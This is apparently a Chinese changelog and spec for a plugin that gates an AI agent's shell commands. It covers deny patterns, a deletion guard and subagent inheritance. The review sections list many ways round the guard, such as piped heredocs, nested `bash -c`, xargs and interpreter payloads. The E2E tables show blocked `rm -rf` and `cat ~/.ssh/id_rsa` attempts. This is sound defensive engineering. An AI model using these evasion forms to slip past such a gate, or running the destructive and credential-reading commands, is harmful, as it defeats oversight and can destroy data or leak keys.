- **核心变更**：新增 `.github/workflows/ci.yml`（`pull_request` 目标 `main` + `push` 到 `main`，`permissions: { contents: read }`，`concurrency` 按 workflow + PR 号/ref 取消陈旧运行，Node 24 + `cache: 'npm'`），自动运行 `npm ci`、`check:privacy`、`typecheck`、`build` + `git status --porcelain lib/` 同步门禁、`test`、`test:flow`、`test:pathtrust`、`test:defaults` 与 `release:notes`；依赖本机 DSH 宿主或实时路由的 `test:compose`、`test:v4`、`test:intent`、`test:e2e` 明确排除在远程 CI 之外。同步更新 `.github/workflows/release.yml` 注释（去除已过时的「公共 registry 装不上」表述，改为说明发布工作流刻意跳过 `npm ci` 直接发布已同步的 `lib/`）、`README.md`、`README.zh.md`（区分 macOS CLI/Windows 桌面真实 DSH 运行时验证与 Ubuntu Node 24 插件层 CI）、`AGENTS.md` 与本 spec §发布流程。
- **验证**：`npm run check:privacy`、`npm run typecheck`、`npm run build`、`npm test`（含隔离 `HOME=$(mktemp -d)` 下无 `~/.dsh` 的 `patch-icon.test.mjs` 36/36 全绿）、`test:flow`、`test:pathtrust`、`test:defaults`、`release:notes` 全绿，并在 `main` 推送后验证 GitHub Actions `ci.yml` Ubuntu Node 24 实跑通过。

### v0.18.2（2026-12-14）：修复 DSH `0.3.0-rc.2` 默认 semver 拒绝（issue #7）+ 固化预发布门禁

- **根因**：`0.18.1` 把七个 `@deepseek-ai/dsh-*` `peerDependencies` 设为 `>=0.1.0-rc.6 <0.4.0-0`。在不带 `{ includePrerelease: true }` 的默认 `node-semver` 解析（`semver.satisfies(ver, range)`）下，该比较集里没有任何 `0.3.0-*` 预发布项，导致 `0.3.0-alpha.1`、`0.3.0-rc.1`、`0.3.0-rc.2` 均返回 `false`（issue #7，@GooDAnDReaDY）。
- **核心变更**：
  - `package.json`：七个 `@deepseek-ai/dsh-*` peer 全部更新为 `>=0.1.0-rc.6 <0.4.0-0 || >=0.3.0-alpha.1 <0.4.0-0`（`@deepseek-ai/cordis` 与 `@deepseek-ai/schemastery` 不变）；版本升至 `0.18.2`；`devDependencies` 新增 `semver`（无新增运行期依赖）。`src/` 与 `lib/` 运行时代码零改动。
  - `scripts/smoke.test.mjs`：新增 `peerDependencies semver compatibility (v0.18.2, issue #7)` 回归测试，覆盖 `0.18.1` 红对照（`>=0.1.0-rc.6 <0.4.0-0` 默认拒绝 `0.3.0-rc.2`）以及全部 7 个 `@deepseek-ai/dsh-*` peer 在**默认模式**（`0.1.0-rc.6`、`0.2.0`、`0.3.0-alpha.1`、`0.3.0-rc.1`、`0.3.0-rc.2`、`0.3.0` 通过，`0.4.0-rc.1`/`0.4.0` 拒绝）与 **`{ includePrerelease: true }`**（额外通过 `0.2.2-rc.5`，拒绝 `0.4.0-rc.1`/`0.4.0`）的双模式断言；并加结构守卫校验 `AGENTS.md` 与本 spec 保留该门禁规约。
  - 文档与规则：`AGENTS.md` 与本 spec 固化「每次扩展 `@deepseek-ai/dsh-*` peer 到新 minor/major 线时，必须附带显式预发布下界分支并过 `npm test` 双模式门禁」；`README.md` / `README.zh.md` 同步支持范围说明并在 Contributors 表登记 @GooDAnDReaDY（#3、#7）；`CHANGELOG.md` 中英双半区补入 `0.18.2` 条目并致谢 @GooDAnDReaDY。
- **验证**：`npm run typecheck`、`npm run build`（`lib/` 无脏差异）、`npm test`（smoke 147 项 + patch-icon 41/41）、`test:flow`、`test:pathtrust`、`test:defaults`、`test:v4`（189 迁移 / 10 注入 / 3 红拒）、`test:intent`（绿 5/5、红对照 0/5）、`release-notes.mjs`（`0.18.2` / `v0.18.2`）、`check:privacy`（81 tracked files clean）全通过；临时目录 `npm pack` 隔离验证：`evaluatePluginCompatibility(manifest, {}, '0.3.0-rc.2')` 与 `0.3.0-rc.1` 均为 `undefined`、默认 `semver.satisfies('0.3.0-rc.2', range)` 7 个 peer 全为 `true`、隔离 `dsh 0.3.0-rc.2` `--dump-config` 含 `auto-mode` 且 `--port 0 --no-open` 启动写入 `boot`（`dsh-automode v0.18.2 active`）。**边界**：`0.3.0-rc.2` 隔离启动未接真实 LLM 路由，未重跑真实模型回合。

### v0.18.1（2026-12-14）：DSH `0.3.x` 兼容（PR #6）+ 图标补丁适配 `0.3.0-rc.1` + `$defaults` 收尾

- **核心变更**：合并来自 @Vertudo 的 [PR #6](https://github.com/log-li/dsh-automode/pull/6)（[issue #5](https://github.com/log-li/dsh-automode/issues/5)），将七个 `@deepseek-ai/dsh-*` peer 上界从 `<0.3.0-0` 放宽至 `<0.4.0-0`；`src/` 与 `lib/*.js` 运行时零改动，`lib/types/config.d.ts` 按 `src/config.ts`（`8712a31`）同步重建以保证 `npm run build` 净工作区。
- **图标补丁适配 `0.3.0-rc.1`**：`@deepseek-ai/dsh-client-ui-permission-presets@0.3.0-rc.1` 在 minify 产物上引入了按 surface 区分的 `permissionGlyph(value,surface)`（`menu` / `trigger`），导致旧 `0.2.2-rc.5+` 锚点全失配（`npm test` 自适应段 4 项红）。`patches/dsh-permission-preset-icon.mjs` 新增首位形态 `minified bundle (0.3.0-rc.1+)`，对应 `OPTION_GLYPH_COMPACT_SURFACE` 保留 `surface` 回退参数；`scripts/patch-icon.test.mjs` 新增 4 条 synthetic 用例并扩展自适应段篡改锚点匹配，全套 **40/40 通过**。
- **文档与归档**：`CHANGELOG.md` 中英双半区同步收口 `0.18.1`（纳入 `0.3.x`、图标补丁与 `$defaults` 顶层修复，并致谢 @Vertudo 与 @kuhaku9527）；`README.md` / `README.zh.md` 贡献者表登记 @Vertudo 并更新 `0.3.0-rc.1` / `0.3.0-rc.2` 支持说明；本机 macOS `0.3.0-rc.1` 隔离实测结果回填「版本支持声明」。

### v0.18.1 含入（原未发布，2026-11-25）：DSH `0.2.2-rc.5` 客户端 bundle 改为 minify —— 图标锚点补第二套形态

- **触发**：用户要求「automode 的图标加上」。核对本机安装（`@deepseek-ai/dsh` `0.2.2-rc.5`，全局 CLI 树 `~/.npm-global`，profile 经 `profiles/node_modules/@deepseek-ai/*` 软链到同一份）发现：宿主半边仍是本脚本 2026-11-23 打的补丁（`already patched`、sidecar 在场），**客户端半边 marker 缺失、锚点全失配** ⇒ 权限选择器里 Auto mode 没有 ⚡（其它三档有内置 glyph）。
- **根因**：`0.2.2-rc.5` 的 `dsh-client-ui-permission-presets/lib/client.js` **改成 minify 产物**——`function permissionGlyph(value){return permissionGlyphs.get(value)}`、`const icon=permissionGlyph(option.value)`、`permissionGlyph(currentValue)`；补丁原先只认 `0.1.7-rc.2`–`0.2.1-rc.2` 的可读源码形态（带空格与换行），三处锚点 count 全 0。宿主半边 `lib/index.js` 形状未变，锚点仍命中。
- **决策**：把客户端锚点改成**按形态分套**（`CLIENT_EDIT_SETS`，minified 在前、source-shaped 在后），逐套试、第一套全命中才写，报告点名命中形态；宿主半边收成单套 `HOST_EDIT_SETS`。**不猜未实测形态**这条不变——新形态只在本机真实字节上核对过才入清单。
- **改动**：
  - `patches/dsh-permission-preset-icon.mjs`：`patchFile()` 接 `editSets`（有序形态列表），新增 `missingAnchors()`；失配时只报**最接近的那套**的 miss 并附「tried: …」一行；命中多套形态时输出 `anchor shape: <label>`。minified 形态的注入体用紧凑单行写法（`OPTION_GLYPH_COMPACT`），source 形态保持原多行写法。
  - `scripts/patch-icon.test.mjs`：新增 minified fixture（`CLIENT_MINIFIED`）与四条用例（apply / `node --check` / 幂等 / 篡改红对照）；自适应段（真机字节）的篡改锚点改成按形态二选一，并新增「注入体必须用 bundle 自己的 `react/jsx-runtime` 绑定名」的断言（改名只在渲染期炸，parse 抓不住）。
- **验证（2026-11-25）**：
  - `npm test`：smoke 全绿 + `node scripts/patch-icon.test.mjs` **36/36 通过**（含「real install as-is (0.2.2-rc.5)」与真机字节红对照、jsx 绑定名断言）。
  - `node patches/dsh-permission-preset-icon.mjs --dry-run`（真实安装，打补丁前）：宿主 `already patched`，客户端 `would patch`，并报告 `anchor shape: minified bundle (0.2.2-rc.5+)`。
  - **真机应用**：`patched  …/dsh-client-ui-permission-presets/lib/client.js`（`0.2.2-rc.5`），产物过 `node --check`，marker 在场，隔壁留 `client.js.pre-dsh-automode-icon.bak`（可逐字节回滚）。宿主半边 `already patched`（2026-11-23 打过，运行中实例的 boot 记录 `2026-11-25T03:26:31Z` 晚于该补丁）。
  - **真机字节渲染断言**（Node + 真 `react/jsx-runtime`，直接取已打补丁产物的 `optionGlyph`）：9 项全过——svg 16×16、外框 shield 字面量 + `stroke: currentColor`、内层是声明的 bolt 且 `fill: currentColor`、无 `icon` 与空串都回退 `permissionGlyph(value)`。
  - **★ 第一次「补丁打了、图标却没出来」的根因（2026-11-25 实测）**：日常 Web GUI 的**运行时不是** `~/.npm-global` 那棵树，而是 App 打包的 `app.asar`。证据链：`~/bin/dsh` → `…/DeepSeek Harness.app/Contents/Resources/runtime/cli/bin/dsh`（`ELECTRON_RUN_AS_NODE=1 exec … app.asar/dsh/node_modules/@deepseek-ai/dsh-desktop-host/lib/cli.js`），该 `cli.js` 顶部 `import { runCli } from "@deepseek-ai/dsh/lib/bin.js"` **解析到 asar 内那份**；`lsof` 显示监听端口与全部 MCP 子进程都是 `DeepSeek Harness` 这个二进制。两棵树版本号相同（都 `0.2.2-rc.5`）但**产物不是同一份**（权限选择器内联样式哈希 asar=`SJRB_q` / CLI=`iWlSmW`）。⇒ 改 `~/.npm-global/**` 的宿主/客户端产物**不影响日常 GUI**；「版本号相同」不能推断「同一份产物」。
  - **真实浏览器 E2E（已跑，2026-11-25）**：用 `~/.npm-global` 的 CLI 在同一 `DSH_HOME`、同一 `web` profile 上另起实例（:3096，临时），两项证据同时成立：
    ① 服务出去的组合产物 `plugins/??…/dsh-client-ui-permission-presets/client.js…&rev=…` **含本脚本 marker**、内联样式哈希为 CLI 树那份（`iWlSmW`），说明补丁真的到达浏览器；
    ② 真实浏览器打开该实例的权限菜单：`Auto mode` 行渲染 16×16 `svg`——外框 shield 字面量 + 内层 bolt 路径逐字匹配，触发器 `aria-label="访问模式，当前：Auto mode"`，五个菜单项（三内置 + auto-mode + 原生 auto review）都有 glyph，无 `pageerror`。
  - **切换落地**：`~/bin/dsh` 从 App 运行时启动器改指向 `~/.npm-global/bin/dsh`（`ln -sfn`，可 `ln -sfn` 回 App 路径即回滚），用户重启 web 宿主后即跑在打补丁的树上。

- **边界**：Desktop 的 `app.asar` 仍是已签名只读包，**不修改**（改它会破坏签名、且下次更新覆盖）；因此「改 `node_modules` 让 UI 变化」这类补丁只对**用 npm 安装的那份 CLI 起的实例**有效。要让日常 Web GUI 吃到补丁，必须让宿主跑在 CLI 树上（本机已按上条切换）；否则只能等上游原生支持预设 `icon`。

- **独立 review（2026-11-25，跨模型家族）与处置**：无【严重】。逐条核验后：
  - 【中等·采纳 #1】`already patched` 复验原先硬编码 `editSets[0].edits` → 改为遍历全部形态（当前不可触发，但宿主将来分形态会把自己打的补丁误判成 `natively supported`）。
  - 【中等·采纳 #2】注入体写死 `react_jsx_runtime` 绑定名、无防复发断言 → 自适应段新增绑定名断言（实测回显 `binding=react_jsx_runtime`）。
  - 【中等·采纳 #3】spec 里 E2E 占位悬空 → 已按实际结果回填，并显式登记「浏览器目视未跑」。
  - 【中等·采纳 #4】CHANGELOG 写「一条锚点失配」与事实（三条全灭）不符 → 改为「锚点全失配的报告」。
  - 【轻微·采纳 #5/#6/#10】spec 用例计数、`anchor shape` 措辞、补丁头注释语法一并修正。
  - 【轻微·未采纳 #7】source-shaped 形态的标签未断言：已顺手在 dry-run 用例补断言（成本一行）。
  - 【轻微·不修改 #8/#9】只报最接近形态的 miss（附 `tried:` 行兜底）、双形态并存时 first-match-wins：均为已声明契约，加详细输出只会让报告噪声变大。

### 未发布（2026-11-04）：`$defaults` 对顶层 `allow` / `deny` 生效

- **触发**：2026-11-04 活体排查（用户追问「测试临时文件为什么不让删除」）时发现：单条 `trash <file>` 本应命中内置 allow 频带 `trash *`，实际走了分类器。审计 `decisions.jsonl` 里 `matched allow glob` 最后一次出现是 2026-10-29；2026-11-03 两个 profile 把 `allow` 改成 `['$defaults', …lark-cli…]` 之后一条都没有。
- **根因**：`expandDefaults` 只在 `rules.deny / rules.allow / rules.environment` 三处被调用；顶层 `allow` / `deny` 被原样 `compileGlob` / `compileRegex`。字面 `$defaults` 编译成 `^\$defaults$`（allow）与一条永远匹配不到的正则（deny），内置列表整批消失。README 只承诺 `rules.*` 支持 `$defaults`，而 profile 注释按「顶层也支持」写——文档与实现的静默分歧。
- **决策（用户 2026-11-04 拍板，选方案 ①）**：顶层 `allow` / `deny` 同样展开 `$defaults`；数组里省略该 token 时仍按用户原样使用（不偷偷补内置）。
- **改动**：
  - `pre-execute.ts` / `index.ts` 的编译点改为 `expandDefaults(config.deny, 'deny')` 与 `expandDefaults(config.allow, 'allow')`。
  - `expandDefaults`（`config.ts`）的 token 匹配改为忽略首尾空白（`" $defaults "` 也展开）——同属「静默失效」这一类，近失手不该悄悄变成一条永远不匹配的模式。
  - `scripts/e2e-defaults-bands.mjs`（新增，可复跑）：假宿主驱动编译产物 `lib/`、`HOME` 重定向到临时目录，断言闸门层真的命中内置 allow / deny 频带并落审计。
  - smoke 增断言：展开保留内置与自定义条目、散文作用域仍过滤 subject-only 内置模式（提到敏感名字不硬拒）、空白 token 仍展开、`classifyBand` 层「未展开 → classify / 展开 → allow」的对照、两个编译点「必须展开 + 不得回退到原样编译」的结构守卫。
  - README 中英的 `$defaults` 段落与参数表同步（含「不带 `$defaults` 覆盖 `deny` 会移除全部内置硬拒绝」的提醒）。

- **独立 review（2026-11-04）与处置**：跨家族路由不可用（三次派发分别指向两个外部 provider，全部在会话内失败、无收尾消息）；改用**独立上下文**的同家族 reviewer，findings 从会话日志回收后逐条复核：
  - 【中等·采纳】profile 里原本一律失效的**自定义** `allow` 条目会随之内置条目一起恢复生效——已在 CHANGELOG 与 README 写明（提醒升级前复核该列表）。
  - 【轻微·采纳】README 原句「展开上述每一个数组后编译频带」对 `rules.*` 不成立 → 改为「`deny`/`allow` 展开后编译，`rules.*` 作为散文交给分类器」。
  - 【轻微·采纳】测试缺口：补「自定义 deny 与 `$defaults` 混用仍生效」「散文作用域仍过滤 subject-only 模式」「结构守卫断言不存在原样编译」。
  - 【轻微·采纳】token 近失手（多余空白）静默 no-op → 改为忽略首尾空白。
  - 【轻微·不修改】重复条目只影响审计 detail 里被点名的模式，两个频带都是 match-any，顺序不改变判定。
- **边界**：只修「配置写了不生效」，不改频带判定顺序（deny 先于 allow、删除守卫先于 allow 均不变）。
- **验证（2026-11-04）**：
  - `npm test`：145 条 smoke（含本轮扩展的断言）+ 31 条补丁自测全绿；`node scripts/e2e-defaults-bands.mjs` 绿；`lib/` 已重建，`lib/types/config.d.ts` 的工具链漂移**不入本次提交**（见已知问题 A）。
  - **隔离实例 E2E（`scripts/e2e-defaults-bands.mjs`，真打代码 + 真审计产物）**：`HOME` 指向临时目录、直接驱动编译产物 `lib/`，配置取与活体同形的 `allow: ['$defaults', 'probe-cmd *']` 与 `deny: ['$defaults']`；探针走闸门注册的 `tools/pre-execute`，会话预设 `auto-mode`。**绿**：`ls /tmp` → 审计 `pre-execute-allow: matched allow glob /^ls.*$/`；删容器类命令（`docker … system prune`）→ `pre-execute-deny: matched deny pattern /docker\s+(volume\s+rm|system\s+prune|container\s+prune)/`。**红对照**：同一探针换 `git archive HEAD lib` 的旧产物 → 两条审计都不出现（`ls` 落到分类器并因 `no classifier route` 被拒，删容器类命令不再被硬拒），证明修复前内置列表确实整批消失，不是匹配逻辑的问题。
  - **边界（如实标注）**：本机从沙箱 shell 起 `dsh headless` 取不到钥匙串凭据，跑不了「真模型回合」；上面这层是「真实插件代码 + 真实审计落盘 + 隔离 HOME」，不是真机真模型的端到端。真机侧旁证：修复前活体审计里 `matched allow glob` 自 2026-10-29 起完全消失，与红对照方向一致。

### v0.18.0（2026-11-04）：删除守卫接进闸门 + 子会话按祖先继承（issue #4）

- **触发**：issue #4（用户实测，Windows 11 + DSH Desktop，`0.17.0`）——`rm -rf ./automode-repro` 在 auto-mode 会话里成功执行，`decisions.jsonl` **行数与 SHA-256 前后完全一致**（2326 行），而同会话 `echo " .env"` 照常被 deny 并留痕。同一 issue 还报出 3 个 AgentTeams worker 会话 `permissions.preset` 为 `null`、审计 0 条。
- **核实（逐条，不采信 issue 的推断直接改码）**：
  1. 删除守卫只有唯一调用点 `bands.ts` 的 `classifyBand`（approval 瀑布 `index.ts:227` 才走到），闸门的 import 里没有 `matchDeletion` ⇒ 该档在生产路径上从未执行。
  2. 调用点传的是 `` `${reason}\n${commandText}` ``，`DELETION_RE` 的 `^` 无 `m` 且字符类不含 `\n` ⇒ 除命令自带 `;&|` 外**必然 miss**；实测 `"escalate: …\nrm -rf x"` 与 `"\nrm -rf x"` 均 MISS。**该档因此是死代码**，不只是「没接线」。
  3. 非提权 bash 调用只有 `isEscalation` / `isOutOfTreeFileOp` 两个入口能进分类器，`rm` 两者都不满足 ⇒ 透传，且透传分支不写任何审计事件。
  4. 子会话 `preset:null` 的根因在**宿主**：`dsh-subagent` 的 `captureDelegatedPolicyOverrides` 只传播内建 `auto` / `danger-full-access` 身份，第三方预设不写，并把子会话 `approval/policy` 钉成 `never`。插件侧不改继承就永远够不着子会话。
- **决策（用户 2026-11-04 拍板）**：
  - **闸门层一律硬拒 `rm` 类删除**（含工作区内的 `rm -rf node_modules`），理由指向 `trash`；不做「只拒工作区外」的折中。
  - **子会话按祖先继承**，只跑确定性层（deny + 删除守卫 + allow 频带 + 文件信任检查），**不进分类器**（子会话无审批出口）。
  - **修法边界**：删除守卫的输入**只取命令原文**，绝不拼 `reason`——既修锚点 miss，又守「只扫操作、不扫散文」的硬约束。
- **识别面（实现取向：分段 + 词法，而不是一条大正则）**：先按 `;` `&&` `||` `|` `&` 与换行切段（复用 `splitShellSegments`），再剥 `VAR=value` 赋值与包装词（`sudo`/`doas`/`env`/`command`/`nohup`/`time`/`exec`/`builtin`/`nice`/`stdbuf`/`xargs`），取命令词的 basename（`/bin/rm`、`./rm`、`\rm` 归一）；删除命令词 = `rm`/`unlink`/`shred`/`srm`/`wipe`/`del`/`erase`/`Remove-Item`，`rd`/`rmdir` 仅在带 `/s` 时算；子命令形式 = `git rm`、`git clean -<含 f 的旗标>`、`find … -delete`、`rsync --delete*`；解释器载荷（`sh/bash/zsh/fish/pwsh/powershell` 的 `-c`/`-Command`、`cmd /c`）**递归**再判一层。
- **误报面（已知，写入 README）**：引号包住的删除字样（`printf '%s' "rm -rf"`）会被拒；`echo *` / `git log*` 等 allow 频带命令不受影响（删除守卫先于 allow 频带）。写文档用 `write` 工具。
- **发布前第二轮独立 review（跨家族，release gate）**：结论 `BLOCK RELEASE`，报 3【严重】+ 2【中等】+ 若干【轻微】，逐条复现后**全部采纳并已修**：① heredoc 被管道送进执行器时仍当数据剥掉（`cat <<EOF | sh`）；② `xargs` 取值选项不剥值（`xargs -I {} rm -rf {}`、`-n 1 rm`）；③ 引号层吃深度预算（`bash -c 'bash -c "rm -rf x"'` 到第三层停扫，含 `\"` 转义形态）；④ `env -u PATH rm` 漏（`env` 未列入取值型包装词）；⑤ 未宣称的 exec-runner（`timeout`/`setsid`/`strace`/`watch`/`npx -c`）。另修 `git rm --cached` 误拒、Windows 反斜杠路径归一、README 的 `Remove-Item -Recurse` 措辞。修完用 58 条命中 + 19 条误报矩阵回归（0 mismatch），并把全部形态钉进 smoke 的 hits/misses 清单（矩阵用例从 21 条扩到 51 条；**教训**：原 hits 清单只有一层转义/无取值选项/无管道 heredoc，所以三轮修复都能全绿发布）。- **第三轮 review（同一发布闸门，修复后复审）**：结论仍 `BLOCK RELEASE`，又报 12 类形态；逐条复现后**采纳可确定性闭合的 8 类**：`env -u A -u B rm`（重复取值选项）、`xargs -I {} -R 3 rm` / `xargs -N 1 rm`（BSD 旗标）、4 层以上 `bash -c` 嵌套（载荷深度上限 3→8）、`perl -e 'unlink(q(f))'` / `php -r "unlink('f')"`（括号与 `-r` 载荷）、`echo rm -rf x | sh`（管道送进解释器时把上游词按其自身命令再扫一遍）、`timeout -k 5 5 rm`（重复取值 + 时长操作数）、`xargs -I`/`env` 后跟另一个选项时的取值剥离。**刻意不闭合（已写入 README 承诺边界与已知问题 2c）**：语言 API（`fs.unlinkSync`/`os.remove`/`File.delete`）、`awk 'BEGIN{system(...)}'`、运行时拼出的命令词（`sed` 改写）、`docker exec … rm`——文本扫描不可见。- **不做的事（刻意）**：不做「一切不可逆删除」的宣称（解释器内 API 载荷如 `shutil.rmtree`、覆盖写、`mv … /dev/null` 仍在盲区，见已知问题 2c）；不给子会话接分类器（见 2b）；不放宽宿主 `approval/policy: never` 的钉法（那是宿主的安全默认）。
- **独立 review（跨家族，独立上下文）后的修正**：review 报【严重】2 条 + 【中等】3 条 + 【轻微】若干，逐条自查复现后**全部采纳**并已修正：
  1. 【严重】组合短旗绕过——`bash -lc`、`sh -cx`、`bash -ilc` 不进解释器载荷递归（`-c` 只按整 token 匹配）⇒ 改为按旗标簇匹配（`-[A-Za-z]*c[A-Za-z]*`）。
  2. 【严重】包装词解析只认删除命令作为取值 ⇒ `sudo -u root sh -c "…"`、`sudo -u root xargs rm -rf`、`eval rm -rf`、`su -c "…"`、`busybox rm -rf` 全部漏；改为**按包装词类型**剥离取值（取值型/用户型分开），并补 `eval`、`busybox`、`su`、`runuser`、`sg`、`chroot`、`fakeroot`、`ionice` 到包装词集合。
  3. 【中等】命令替换不扫 ⇒ `$(rm -rf …)`、反引号、以及 `git commit -m "$(rm -rf x)"` 漏；改为在段内做平衡扫描后递归（忽略引号，双向 fail-closed）。
  4. 【中等】`find … -exec sh -c "rm -rf {}" \;` 漏；`-exec` 后是解释器/包装词时递归载荷。
  5. 【中等】子会话自身非空 preset 不终止继承（过严）；改为自身预设优先（见上）。
  6. 【轻微】`printf '%s' "rm -rf"` 等「引号当参数」其实**不会**被拒——原 README/spec/系统提示的措辞把这说成会拒；三处已按实测更正为「只看会被执行的文本」。
  7. 【轻微】`xargs echo rm -rf` 误拒（取值剥离把 `echo` 当参数值）；取值剥离改为只对**取值型**包装词生效。
  8. 【轻微】heredoc 消费者按「行首词」判定（`export E=1; cat <<EOF` 会被当执行体）；改为回溯到最近命令分隔符。
  9. 【轻微】`.exe`/`.cmd` 后缀（`powershell.exe -Command`、`rm.exe`）漏；`commandWordOf` 去后缀。
  10. 【轻微】审批路径的 `deletion-guard` 审计事件无用例钉住；补结构断言。
- **本轮 E2E 结果（2026-11-04，隔离实例 `/tmp/dsh-e2e-am018`：`HOME` 与 `DSH_HOME` 同时隔离，宿主 CLI 与 profile 独立，模型 `ocg-1/deepseek-v4.1-flash`）**：

  | # | 链 | 结果 | 证据 |
  |---|---|---|---|
  | A1 | 加载 | ✅ | 隔离 home 的 `decisions.jsonl` 首行 `event:boot … dsh-automode v0.18.0 active (failClosed=true, preExecute=true)`；`--dump-config` 含 `- id: auto-mode` |
  | A2 | 进入 auto mode | ✅ | 驱动走 `ctx.commands.execute(agent,'/auto')` → `{"kind":"success","text":"Auto mode enabled."}`；会话日志 `permission/preset{preset:"auto-mode"}` |
  | A6 | 删除守卫拦下 | ✅ | 真回合里模型执行 `rm -rf victim-dir` → 审计 `pre-execute-deny`「deletion guard: permanent deletion command detected (rm)」→ **目标目录与文件仍在**（`ls` 证）；模型可见的工具结果是 `Error: dsh-automode denied this action (deletionGuard): … use \`trash <file>\` …`；会话日志 `tool/result.isError=true` |
  | A7 | 子会话继承 | ✅ | 父会话用 `subagent` 派生子会话，子会话执行 `mkdir -p child-dir && rm -rf child-dir` → 审计 `pre-execute-deny … inheritedFrom=<父会话 id>`（子会话 id 为裸 UUID）+ 首次 `pre-execute-inherited`；**`child-dir` 从未创建**（整条复合被拒）；子会话把拒绝原文回报给父会话 |
  | B（升格） | 非 auto-mode 不干预（2026-11-04） | ✅（口径见 B 类条目） | 不执行 `/auto` 的回合：`permission/preset{workspace-write}`，审计仅 `event:boot`、无任何 `pre-execute-*`；错误文本来自宿主沙箱而非本插件；命令未真正执行（宿主沙箱后端缺失，如实标注）|
  | C（注入文案） | 模型实际看到的完整输出 | ✅ | 活体会话的 runtime-context 消息里读回 `Auto-mode deletion policy: permanent deletion commands …` 原文（与 `auto-mode:allowlist` 段同处），证明新增提示确实注入到模型可见面 |
  | 部署后活体复验 | 真实在用实例（重启后） | ✅ | 重启后 `event:boot … v0.18.0` 落**真实**审计日志；父会话（`session-c48d1538…`）执行 `rm -rf /tmp/<测试目录>` → 工具返回 `denied this action (deletionGuard) …`，`pre-execute-deny` 记 `deletion guard … cmd=`，目标目录与文件仍在；`trash /tmp/<测试文件>` 正常执行（exit 0，文件进回收站）；同一会话派生的子代理（裸 UUID `f583e5b1…`）执行 `rm -rf /tmp/<测试目录>` → 先 `pre-execute-inherited`（ancestor = 父会话 id），再 `pre-execute-deny … inheritedFrom=<父会话 id>`，子代理自身回报 `STEP2: Error: dsh-automode denied …` + `STEP3: yes`（目录仍在）。模型可见面另有 `Auto-mode deletion policy: …` 注入段（证明重启确实加载 v0.18.0）。**边界**：这是「已部署版本在真实实例上按预期工作」的证据，不替代隔离实例的回归（真实实例会随用户配置变化，不能当固定夹具）|
  | 红对照 | 旧版（`v0.17.0` 产物） | ⚠️ **未取得**（如实标注） | 把 profile 的插件链接指向 `git archive HEAD` 的 v0.17.0 副本后，隔离实例能 boot（`event:boot … v0.17.0`）且 `/auto` 成功，但真回合**未产生任何 assistant/tool 消息**（`agent/inbox/spliced` 随即被移除、无 `turn/end`），因此无法在该实例里复现「旧版执行 rm」。红侧证据改由 issue #4 的实测（2326 行 + SHA-256 前后一致、目录已删）与代码路径核验承担；**未把旧版红对照算作已通过**。 |
  | A3 | deny 拦下（重跑，2026-11-04） | ✅ | 真回合里模型执行 `cat ~/.ssh/id_rsa` → 审计 `pre-execute-deny`「matched deny pattern /(?<![a-zA-Z0-9?.])\\.ssh\\//」；工具结果 `isError=true` 且**无任何文件内容**，模型回报 `RESULT: no` |
  | A4 | allowPath 提权桥接（重跑，2026-11-04） | ✅ | 真回合里模型请求 `danger-full-access` 执行 `cp /tmp/dsh-e2e-allow/src.txt /tmp/dsh-e2e-allow/out.txt` → 审计 `pre-execute-bashop(esc=true bashDests=["/tmp/dsh-e2e-allow/out.txt"])` → `pre-execute-allow`「curated allowPath」→ `approval-bridge`「curated allowPath escalation auto-allowed」→ `decision allowed-once`；**零分类器、零人工**，目标文件真写出（内容 `bridge-src`，工具结果 `isError=false`，模型回报 `RESULT: yes`） |
  | A5 | 会话格式（重跑，2026-11-04） | ✅ | `DSH_V4_NODE_MODULES=~/.npm-global/lib/node_modules/@deepseek-ai/dsh/node_modules npm run test:v4` → `PASS — 189 migrated · 10 injection record(s) · 3 red refusal(s) · green ok · 2.1s`（harness v4）。**取法提示**：全局 dsh 安装的 `@deepseek-ai/` 顶层只有 `dsh` 一个包，真正的 session-format 包在 `dsh/node_modules` 下，直接指向父目录会 SKIP |

  **边界**：A6/A7 是活体真回合（真模型、真工具管线、真审计日志、真目标侧核对）；未覆盖的是真实浏览器 UI 与 Windows 平台。`docs/auto-mode-flow.*` 图表**未重绘**——其粒度只到「层」，不含守卫步骤，README 的文字管线与本节已同步；要重绘需用原来的图表工具重新生成 HTML/PNG，本次不伪造。

### v0.17.0（2026-10-17）：DSH `0.2.x` 支持声明 + `icon` 补丁的判据与诊断修正

- **触发**：本机宿主升到 `0.2.1-rc.2`（App 与全局 CLI 同版本），越过了 peer 声明的上界 `<0.2.0`。**问题不在运行时**——代码在该宿主上实测全通（证据表见「版本支持声明 → `0.2.x` 的验证记录」）；问题在**对外声明与事实不符**三处：
  1. peer 范围 `>=0.1.0-rc.6 <0.2.0` 覆盖不到 `0.2.x` 的正式版（`0.2.0`/`0.2.5` 判 invalid）；**注意**实测宿主 `0.2.1-rc.2` 属预发布，改写后的范围同样不覆盖它（semver 预发布规则，旧范围对 `0.1.7-rc.2` 也一样），见「版本支持声明」的说明；
  2. README（中英）与本节都写「最高支持 `0.1.x`、`≥ 0.2.0` 未验证」；
  3. 补丁脚本对「宿主文件里已有钉点字符串」只报 `already patched`，无法区分**脚本自己写的**与**宿主自带的**——两者的字节特征相同。
- **决策**：`src/` / `lib/` **零改动**；本版只动支持声明、文档与补丁脚本的判据。理由：把「已验证」这一事实落到声明里，比为不存在的破坏性变更改代码更诚实——先证伪「0.2.x 不兼容」，再放宽范围。
- **peer 上界取 `<0.3.0-0`**（而非 `<0.3.0`）：把 `0.3.0` 的预发布一并排除，避免自动跟进未验证的 0.3 线。
- **判据变更（补丁脚本）**：「钉点产物是否在场」不足以区分宿主自带与脚本写入。改用**本脚本必留的 `.bak` 备份**，并加第二层校验：把脚本的 edits 重新应用到该 sidecar，必须逐字节还原当前文件才算 `already patched`；没有 sidecar（或 sidecar 复现不出来）一律判 `natively supported` 并逐字节不动。陈旧 sidecar 因此无法冒领。exit 0 不变。
- **★ 本轮自己踩的坑（留痕）**：初判时我只看「宿主文件里有钉点字符串、且 grep 不到 `dsh-automode` 字样」，就断定「0.2.0+ 宿主原生支持 `icon`」，还把它写进了本节初稿与文档事实清单。**错的**——那个宿主文件是当天 22:10 我方脚本自己写的，隔壁就有 sidecar（前像 `spec.icon` 为 0）。两位子代理各自逐字节复核后驳回，我复核确认。教训：**判断「上游能力」必须排除自家写入**，只看「字符串在场」会把自家人写的当上游；文档事实清单发出前，该类断言要先落到「原件 vs 现装件」的 diff 上。已作废的表述见「版本支持声明 → `icon` 补丁在 `0.2.x` 上的现状」。
